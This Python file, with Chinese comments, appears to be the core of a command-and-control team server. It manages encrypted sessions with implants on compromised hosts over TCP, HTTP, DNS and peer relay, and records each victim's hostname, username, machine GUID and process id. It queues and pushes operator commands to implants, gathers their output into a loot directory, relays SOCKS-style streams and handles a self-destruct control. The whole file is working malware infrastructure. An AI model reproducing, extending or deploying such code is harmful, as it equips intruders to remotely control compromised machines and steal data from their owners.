"""TeamServer 核心：握手、信封分派、任务调度、会话生命周期。

所有传输（TCP / HTTP / DNS / P2P 中继）最终都汇入这里，保证行为一致。
"""

import os
import threading

from ..common import codec
from ..common.config import Config
from ..common.protocol import (MSG_CONTROL, MSG_ERROR, MSG_PING, MSG_POLL,
                               MSG_PONG, MSG_REGISTER, MSG_REGISTER_ACK,
                               MSG_EVENT, MSG_RESULT, MSG_RELAY, MSG_STREAM, MSG_TASK,
                               Handshake, ProtocolError,
                               derive_psk, envelope, now_ms, parse_envelope)
from ..common.purecrypto import x25519_keypair
from ..common.protocol_v4 import load_or_create_p256_key
from .registry import KEEP_DEAD, Registry, Session
from .store import Store
from .meta import dump_meta, load_meta, parse_caps, update_register_meta
from .events import dispatch_event
from .relay_route import handle_relay_msg
from . import adaptive

def _clamp_int(v, default, lo, hi):
    """把任意输入转成 [lo, hi] 内的整数，转不了就返回 default。

    载荷 / 操作员发来的数字字段（sleep、jitter、port…）都用它兜：
    裸 int() 遇到 "abc" / None / 字典会抛异常，异常从 handle() 冒出去
    会直接断掉整条会话；而不夹紧又会让 0 或超大值污染上层逻辑。
    """
    try:
        n = int(v)
    except (TypeError, ValueError, OverflowError):
        return default
    if n < lo:
        return lo
    if n > hi:
        return hi
    return n


class TeamServer:
    def __init__(self, config: Config = None):
        self.cfg = (config or Config().load())
        self.store = Store(self.cfg.db_path)
        self.registry = Registry(self.cfg.max_sessions)
        from .term import TermManager
        self.terms = TermManager(self)
        from .xfer import XferManager
        self.xfers = XferManager(self)
        from .updates import UpdateManager
        self.updates = UpdateManager(self)
        from .desk import DeskManager
        self.desks = DeskManager(self)
        self._key_lock = threading.Lock()
        self.server_priv, self.server_pub = self._load_or_create_keypair()
        self.server_p256_priv, self.server_p256_pub = load_or_create_p256_key(os.path.join(os.path.dirname(self.cfg.path), "server_p256.key"))
        self._builds = {}          # build_id(hex) -> psk bytes
        self._reload_builds()
        self._restore_sessions()
        os.makedirs(self.cfg.loot_dir, exist_ok=True)
    # ------------------------------------------------------------- 密钥管理 --
    def _key_path(self):
        return os.path.join(os.path.dirname(self.cfg.path), "server.key")
    def _load_or_create_keypair(self):
        path = self._key_path()
        if os.path.exists(path):
            with open(path, "rb") as fh:
                raw = fh.read()
            if len(raw) == 32:
                return raw, self._pub_of(raw)
        priv, pub = x25519_keypair()
        os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(priv)
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass
        return priv, pub

    @staticmethod
    def _pub_of(priv):
        from ..common.purecrypto import x25519_base
        return x25519_base(priv)

    def _reload_builds(self):
        self._builds.clear()
        for b in self.store.list_builds():
            meta = b.get("meta") or "{}"
            try:
                import json
                m = json.loads(meta)
                token = bytes.fromhex(m.get("build_token", ""))
                if token:
                    self._builds[b["id"]] = derive_psk(self.server_pub, token)
            except Exception:
                continue

    def _restore_sessions(self):
        """把 DB 里上次运行留下的会话记录装回内存 registry（1.1.2 起 meta 用 JSON + 兼容旧 str(dict)）。"""
        try:
            rows = self.store.list_sessions()
        except Exception:
            return
        now = now_ms()
        for r in rows:
            sid = r.get("id")
            if not sid:
                continue
            # 太久没消息的直接跳过，避免把半年前的记录全装进内存。
            last = r.get("last_seen") or 0
            if last and (now - last) > KEEP_DEAD * 1000 * 2:
                continue
            s = Session(sid)
            s.build_id = r.get("build_id") or ""
            s.hostname = r.get("hostname") or ""
            s.username = r.get("username") or ""
            s.os = r.get("os") or ""
            s.arch = r.get("arch") or ""
            s.pid = r.get("pid") or 0
            s.ip = r.get("ip") or ""
            s.transport = r.get("transport") or "tcp"
            s.parent_id = r.get("parent_id") or ""
            s.host_uid = r.get("host_uid") or ""
            s.first_seen = r.get("first_seen") or now
            s.last_seen = last or now
            s.sleep = r.get("sleep") or 5
            s.jitter = r.get("jitter") or 20
            # http/dns 的会话名由 build_id 派生，第二台机器跑同一份 payload
            # 时会被 rekey 成 session_id_for_ip(build_id, ip)。植入体不认识
            # 这个新名字，仍按老名字投递，靠 alias 对上。
            # DB 里没有 alias 列，重启后必须反算回来，否则那台机器下次
            # 重连时 by_alias 找不到自己，又新建一条，控制台里越堆越多。
            if s.transport in ("http", "https", "dns") and s.build_id:
                try:
                    from ..common.protocol import session_id_for, session_id_for_host
                    bid = bytes.fromhex(s.build_id)
                    known = session_id_for(bid)
                    if s.host_uid:
                        try:
                            known = session_id_for_host(bid, bytes.fromhex(s.host_uid))
                        except ValueError:
                            pass
                    if known != sid:
                        s.alias = known
                except ValueError:
                    pass            # 进程刚起，一条连接都没有。标成离线是诚实，
            # 载荷重连时会被 touch_session 拉回 True。
            s.alive = False
            s.meta = load_meta(r.get("meta"))
            try:
                s.next_beat_s = int(s.meta.get("next_beat_s") or 0)
            except Exception:
                s.next_beat_s = 0
            self.registry.add(s)

    def register_build(self, build_id: bytes, token: bytes, meta: dict):
        bid = build_id.hex()
        psk = derive_psk(self.server_pub, token)
        with self._key_lock:
            self._builds[bid] = psk
        self.store.add_build(bid, meta.get("name", ""), meta.get("transport", ""),
                             meta.get("mode", ""), meta)

    def psk_of(self, build_id: bytes):
        bid = build_id.hex()
        psk = self._builds.get(bid)
        if psk is not None:
            return psk
        # 内存未命中时回查数据库。
        # 场景：cli gen / API 生成新植入体是在另一个进程里写 SQLite，
        # 运行中的服务端内存里还没有这个 build 的 PSK。若不回查，
        # 新植入体握手必然失败并被关闭连接。
        try:
            for b in self.store.list_builds():
                if b["id"] != bid:
                    continue
                import json
                m = json.loads(b.get("meta") or "{}")
                token = bytes.fromhex(m.get("build_token", ""))
                if not token:
                    return None
                psk = derive_psk(self.server_pub, token)
                with self._key_lock:
                    self._builds[bid] = psk
                return psk
        except Exception:
            return None
        return None

    # -------------------------------------------------------------- 握手入口 --
    def accept_hello(self, hello: bytes, peer_ip: str, transport: str):
        """处理 HELLO，返回 (ack, channel, build_id_hex, host_uid_hex)。

        host_uid_hex 在 v2 载荷上是空串。调用方拿到它之后立刻能做「这是不是
        另一台机器」的判断，不必等 REGISTER —— 同一个 NAT 出口后面两台机器
        的 IP 完全一样，握手阶段只有这个字段能分开它们。
        """
        ack, ch, build_id, host_uid = Handshake.server_ack(
            hello, self.server_priv, self.server_pub, self.psk_of,
            self.server_p256_priv)
        return ack, ch, build_id.hex(), host_uid.hex()

    # -------------------------------------------------------- 信封分派主逻辑 --
    def handle(self, sess: Session, env: dict):
        """处理一条已解密信封，返回需要回发的信封字节列表。

        异常绝不能冒到调用方。四个传输层对 handle() 的保护程度不一致：
          * TCP（listeners.TcpListener._handle）：调用点在 while 循环里，
            外层 except Exception 会把整条连接断掉，一条畸形信封
            就等于踢掉一台在线主机；
          * HTTP：冒到 _dispatch 的兜底 except，返回 500，本批响应全丢；
          * DNS：冒到 _loop 的 except 直接 continue，响应静默丢失，
            客户端只能等超时重传；
          * P2P 中继：冒到 RelayPipe.feed，父节点那条管道当场废掉。
        所以兜底放在这里，坏一条只回一条 MSG_ERROR，会话继续。
        """
        try:
            return self._handle_env(sess, env)
        except Exception as exc:
            if self.cfg.get("debug"):
                import traceback
                traceback.print_exc()
            try:
                return [envelope(MSG_ERROR, {"msg": "服务端处理异常: %r" % (exc,)})]
            except Exception:
                return []

    def _handle_env(self, sess: Session, env: dict):
        mtype = env.get("t")
        body = env.get("b") or {}
        if not isinstance(body, dict):
            # 信封格式对但 b 不是 dict（例如植入体 bug 发了 list），
            # 后面所有 body.get 都会 AttributeError。
            body = {}
        tid = env.get("id", 0)
        out = []

        # 任何一条能成功解密的信封都等价于「对端活着且持有本会话密钥」，
        # 所以判活必须在分派之前无条件刷新，而不是只在 POLL 分支里刷。
        #
        # C# 植入体的 session 模式只发 MSG_PING，而早期 MSG_PING 分支只回
        # PONG、从不调 registry.touch()。TCP 会话的 last_seen 全靠
        # listeners.py 里收到数据帧那一行兜底，一旦载荷主循环卡住几分钟，
        # sweep 就把它判死并主动 close，表现为跑着跑着自己下线。
        self.registry.touch(sess.id)
        self._note_beat(sess, body)

        if mtype == MSG_REGISTER:
            self._on_register(sess, body)
            ack_body = {
                "session_id": sess.id,
                "sleep": sess.sleep,
                "jitter": sess.jitter,
                "server_time": now_ms(),
            }
            adaptive.augment_register_ack(sess, ack_body)
            out.append(envelope(MSG_REGISTER_ACK, ack_body))
            try: self.store.requeue_sent(sess.id)
            except Exception: pass
            # 断线期间排队的任务必须在这里补投。
            #
            # TCP 会话是推模式，只有 MSG_POLL 分支会取队列，而 C# 植入体在
            # session 模式下只发 MSG_PING。会话掉线期间下发的命令会永远停在
            # status=0。重连必然先发 REGISTER，这是唯一可靠的下发时机。
            if sess.transport in ("tcp", "relay"):
                # 上一轮下发过、但目标机从没回结果的任务先退回队列。
                # 「写进连接」≠「对端收到」：半开连接 / 载荷主循环卡住时，
                # 帧进了内核缓冲区就没了，任务永久停在「已发送」。
                backlog = self._take_tasks(sess)
                if backlog:
                    out.append(envelope(MSG_TASK, {"tasks": backlog}))

        elif mtype == MSG_POLL:
            self.registry.touch(sess.id)
            out.extend(self.drain_outbox(sess))
            tasks = self._take_tasks(sess)
            if tasks:
                out.append(envelope(MSG_TASK, {"tasks": tasks}))

        elif mtype == MSG_RESULT:
            self._on_result(sess, body)

        elif mtype == MSG_STREAM:
            self._on_stream(sess, body)

        elif mtype == MSG_PING:
            out.append(envelope(MSG_PONG, {"ts": now_ms()}))

        elif mtype == MSG_RELAY:
            handle_relay_msg(self, sess, body, out)
        elif mtype == MSG_CONTROL:
            self._on_control(sess, body)
            out.append(envelope(MSG_PONG, {"ts": now_ms()}))

        elif mtype == MSG_EVENT:
            self._on_event(sess, body)

        else:
            out.append(envelope(MSG_ERROR, {"msg": "未知消息类型 %r" % mtype}))

        return out

    # ------------------------------------------------------------- 各消息实现 --
    def _on_register(self, sess: Session, body: dict):
        hostname = str(body.get("hostname", ""))[:128]
        username = str(body.get("username", ""))[:128]
        # host_uid 正常路径已经在握手 HELLO 里拿到了（v3 协议），这里只是
        # 兜底：HTTP/DNS 的握手与 REGISTER 是两个独立请求，中间服务端可能
        # 重启过，内存里的会话是新装的、host_uid 为空。载荷在 REGISTER 里
        # 再报一次，服务端就能把这条记录补齐，重启前后 id 派生规则一致。
        host_uid = str(body.get("host_uid", "") or "").strip().lower()[:32]
        if not host_uid:
            host_uid = sess.host_uid
        # 身份变了就换会话 id。
        #
        # 会话键是 build_id（TCP）或 build_id 派生的 sid（HTTP/DNS），
        # 同一份载荷投到两台机器上时两边算出的键一模一样。早期实现在
        # 这里直接覆写 sess.hostname/username，于是后上线那台把先上线
        # 那台的身份抹掉，控制台里只剩一台——「Win11 上跑了两遍，回来
        # 一个会话都没有」就是这个：先跑的是本机、后跑的是 Win11，两条
        # 记录叠在同一个 id 上，最后看到的名字是 Win11，用户以为没连上。
        #
        # 判据用 hostname + username 而不是单看 hostname：同机不同用户
        # （Administrator 提权后 vs 普通用户）也是两条独立会话，
        # 合成一条会让后一条的历史任务串到前一条里。
        #
        # host_uid 是比 hostname 更硬的判据，而且更早可用。hostname 可以
        # 被操作员随手改（改成一样的两台机器），host_uid 是 MachineGuid
        # 派生，改不动。v3 载荷在握手阶段就把它带进来了，走到这里通常
        # 两边已经相等；真正起作用的是「同一个 NAT 后面 IP 相同、握手时
        # 又还没拿到 host_uid」的降级路径（v2 老载荷）。
        #
        # 只在「会话已经报过身份」时比对。空值说明这是刚建的会话或服务
        # 刚重启从 DB 装回来的残缺记录，没有可比性，直接覆盖。
        #
        # 两侧都必须有值才算「变了」。早期写成 `hostname and hostname !=
        # sess.hostname`，sess.hostname 是空串时任何非空 hostname 都算不同，
        # 于是「先注册一次只有 hostname、再注册一次补上 username」会被
        # 误判成另一台机器，白换一个 id，控制台里凭空多一条记录。
        changed = False
        if sess.host_uid and host_uid and sess.host_uid != host_uid:
            changed = True
        elif sess.hostname or sess.username:
            changed = (hostname and sess.hostname and hostname != sess.hostname) or \
                      (username and sess.username and username != sess.username)
        if changed:
            old = sess.id
            # 先把旧身份落盘成一条死记录，再换 id。
            # 顺序不能反：rekey 之后 sess.id 已经是新的，
            # 这时再用它写旧身份等于把新会话标死。
            try:
                self.store.upsert_session(
                    old, build_id=sess.build_id, hostname=sess.hostname,
                    username=sess.username, os=sess.os, arch=sess.arch,
                    pid=sess.pid, ip=sess.ip, transport=sess.transport,
                    parent_id=sess.parent_id, sleep=sess.sleep,
                    jitter=sess.jitter, alive=0, host_uid=sess.host_uid,
                    meta=dump_meta(sess.meta))
                self.store.mark_dead(old)
            except Exception:
                pass
            # rekey 前先把新 host_uid 写进会话：rekey 内部要拿它派生
            # 新 id（http/dns 走 session_id_for_host），顺序反了会派生
            # 出一个旧 host_uid 的 id，重启后再也算不回来。
            sess.host_uid = host_uid
            self.registry.rekey(sess)
            try: self.store.migrate_session(old, sess.id)
            except Exception: pass
            self.registry.migrate_parent(old, sess.id)
            self.store.log("info", sess.id, "会话换 id %s -> %s（同一 build 的另一台机器）" % (old, sess.id))
        sess.host_uid = host_uid
        sess.hostname = hostname
        sess.username = username
        sess.os = str(body.get("os", ""))[:64]
        sess.arch = str(body.get("arch", ""))[:32]
        # pid / sleep / jitter 全部走 _clamp_int。裸 int() 在载荷把 sleep
        # 发成 "abc" 或列表时抛 ValueError，注册失败，而注册失败等于这台
        # 机器永远不上线。一个字段畸形不该让整台主机失联。
        sess.pid = _clamp_int(body.get("pid"), 0, 0, 0x7FFFFFFF)
        sess.sleep = _clamp_int(body.get("sleep"), sess.sleep, 1, 86400)
        sess.jitter = _clamp_int(body.get("jitter"), sess.jitter, 0, 90)
        # 中继子会话的父节点由 relay 管道确定，不被空值覆盖
        if body.get("parent") and sess.transport != "relay":
            sess.parent_id = str(body["parent"])
        update_register_meta(sess, body)
        adaptive.apply_register(sess, body)
        sess.last_seen = now_ms()
        self.store.upsert_session(
            sess.id, build_id=sess.build_id, hostname=sess.hostname,
            username=sess.username, os=sess.os, arch=sess.arch, pid=sess.pid,
            ip=sess.ip, transport=sess.transport, parent_id=sess.parent_id,
            sleep=sess.sleep, jitter=sess.jitter, alive=1,
            host_uid=sess.host_uid, meta=dump_meta(sess.meta))
        self.store.log("info", sess.id, "上线 %s@%s (%s/%s)" %
                       (sess.username, sess.hostname, sess.os, sess.arch))
        self.registry.publish("session_update", sess.info())
        self.xfers.on_session_ready(sess)
        self.updates.on_register(sess, body)

    def _note_beat(self, sess: Session, body: dict):
        nxt = body.get("next")
        if isinstance(nxt, (int, float)) and not isinstance(nxt, bool):
            if 1 <= nxt <= 86400:
                sess.next_beat_s = float(nxt)

    def _on_event(self, sess: Session, body: dict):
        try:
            dispatch_event(self, sess, body)
        except Exception:
            pass

    def send_control(self, sess: Session, action: str, seq: int = 0, **fields) -> bool:
        body = {"action": action, "seq": seq}
        body.update(fields)
        return self.send(sess, envelope(MSG_CONTROL, body))

    def _take_tasks(self, sess: Session):
        # 取出与标记已发必须在会话锁内完成。HTTP 植入体可能并发发多个轮询，
        # 早期实现先 pending_tasks() 再逐个 mark_sent()，两个请求同时进来会
        # 拿到同一批任务，同一条命令被执行两次。
        with sess.lock:
            rows = self.store.pending_tasks(sess.id)
            tasks = []
            for r in rows:
                try:
                    raw = r["args"]
                    if isinstance(raw, (bytes, bytearray, memoryview)):
                        args = codec.unpack(bytes(raw))
                    elif isinstance(raw, str) and raw:
                        args = codec.unpack(raw.encode())
                    else:
                        args = {}
                except Exception:
                    args = {}
                tasks.append({"id": r["id"], "cmd": r["cmd"], "args": args})
                self.store.mark_sent(r["id"])
        return tasks

    def _on_result(self, sess: Session, body: dict):
        # task_id / status 用 _clamp_int 兜底：载荷回传畸形值时裸 int()
        # 抛 ValueError 会让这条 RESULT 整条丢失，任务输出已经发过来了。
        # 服务端却因为解析不了 task_id 而丢弃，任务永久停在「已发送」。
        tid = _clamp_int(body.get("task_id"), 0, 0, 0x7FFFFFFFFFFFFFFF)
        data = body.get("data", b"")
        eof = bool(body.get("eof", False))
        status = _clamp_int(body.get("status"), 0, 0, 255)
        if not tid:
            return
        owner, cur_status = self.store.task_owner(tid)
        if owner is None or owner != sess.id or cur_status not in (0, 1):
            return
        if isinstance(data, str):
            data = data.encode("utf-8", "surrogatepass")
        if data:
            self.store.append_output(tid, bytes(data))
        self.registry.publish("task_output", {
            "task_id": tid, "session_id": sess.id, "data": bytes(data),
            "eof": eof, "status": status})
        if eof:
            self.store.finish_task(tid, status if status else 2)
            self.registry.publish("task_done", {
                "task_id": tid, "session_id": sess.id, "status": status})

    def _on_stream(self, sess: Session, body: dict):
        sid = body.get("stream")
        data = body.get("data", b"")
        close = bool(body.get("close", False))
        status = body.get("status")
        cb = sess.streams.get(sid)
        if cb:
            # 植入体的 connect 结果：SOCKS 侧要等它才能回 REP
            if status is not None and hasattr(cb, "on_status"):
                try:
                    cb.on_status(status == "ok", err=body.get("err", ""))
                except Exception:
                    pass
                if status != "ok":
                    sess.streams.pop(sid, None)
                return
            if close and hasattr(cb, "exit_code"):
                cb.exit_code = body.get("code")
            try:
                cb(data, close)
            except Exception:
                pass
        else:
            if self.xfers.handle_stream(sess, body):
                return
            # 未注册的流：可能是子会话流，向父转发
            parent = self.registry.get(sess.parent_id) if sess.parent_id else None
            if parent:
                self.send(parent, envelope(MSG_RELAY, {
                    "child": sess.id,
                    "inner": envelope(MSG_STREAM, {"stream": sid, "data": data,
                                                   "close": close})}))
        if close:
            sess.streams.pop(sid, None)

    def _on_control(self, sess: Session, body: dict):
        act = body.get("action")
        if act == "sleep":
            # 夹紧到 [1, 86400] 秒、jitter [0, 90]%。裸 int() 在载荷发来
            # "abc" / None 时抛 ValueError，异常从 handle() 冒到连接循环，
            # 整条会话直接断；发 0 或负数让 sweep 的 period 变 0，每次扫描都
            # 判死；发 999999 则永不回收。
            sess.sleep = _clamp_int(body.get("sleep"), sess.sleep, 1, 86400)
            sess.jitter = _clamp_int(body.get("jitter"), sess.jitter, 0, 90)
            self.store.upsert_session(sess.id, sleep=sess.sleep, jitter=sess.jitter)
        elif act == "note":
            self.store.upsert_session(sess.id, note=str(body.get("note", ""))[:500])
        elif act == "selfdestruct":
            self.registry.remove(sess.id, "selfdestruct")
            self.store.mark_dead(sess.id)
        self.registry.publish("session_update", sess.info())

    # --------------------------------------------------------------- 任务下发 --
    def task(self, session_id: str, cmd: str, args: dict = None) -> int:
        sess = self.registry.get(session_id)
        if not sess:
            raise KeyError("会话不存在: %s" % session_id)
        # 入队/推送与 _take_tasks 共用会话锁，避免同一条命令双投递。
        with sess.lock:
            tid = self.store.add_task(session_id, cmd, args or {})
            # session 模式：主动推送，不等轮询（relay 子会话同样走推送）
            if sess.transport in ("tcp", "relay") and sess.alive:
                sent = self.send(sess, envelope(MSG_TASK, {"tasks": [
                    {"id": tid, "cmd": cmd, "args": args or {}}]}))
                # 只有真正写进连接才算「已下发」。写失败（半开连接 / 对端已断）
                # 时保持 status=0，载荷重连后由 _on_register 的补投逻辑取走。
                if sent:
                    self.store.mark_sent(tid)
        self.registry.publish("task_new", {
            "task_id": tid, "session_id": session_id, "cmd": cmd, "args": args or {}})
        return tid

    # ------------------------------------------------------------ 发送封装 --
    def send(self, sess: Session, payload: bytes) -> bool:
        """把明文信封加密后交给传输层。

        TCP：直接写 socket（带线程安全投递）。
        HTTP/DNS：植入体是拉模式，无法服务端主动推，因此进 outbox，
                  等植入体下次 POLL 时一并带出。
        """
        if not sess.channel:
            return False
        if sess.transport in ("tcp", "relay"):
            if sess.conn is None:
                return False
            with sess.io_lock:
                try:
                    # seal 与发送必须同一临界区：并发线程各自 seal 后再 send
                    # 会让序号 N+1 先于 N 落 socket，接收端未来帧窗口也难救。
                    return sess.conn.send_frame(sess.channel.seal(payload)) is not False
                except Exception:
                    return False
        # 拉模式：排队
        with sess.lock:
            sess.outbox.append(payload)
            # 防御：避免植入体长期掉线导致内存无限增长
            if len(sess.outbox) > 4096:
                del sess.outbox[:1024]
        return True

    def drain_outbox(self, sess: Session) -> list:
        with sess.lock:
            items = sess.outbox
            sess.outbox = []
        return items
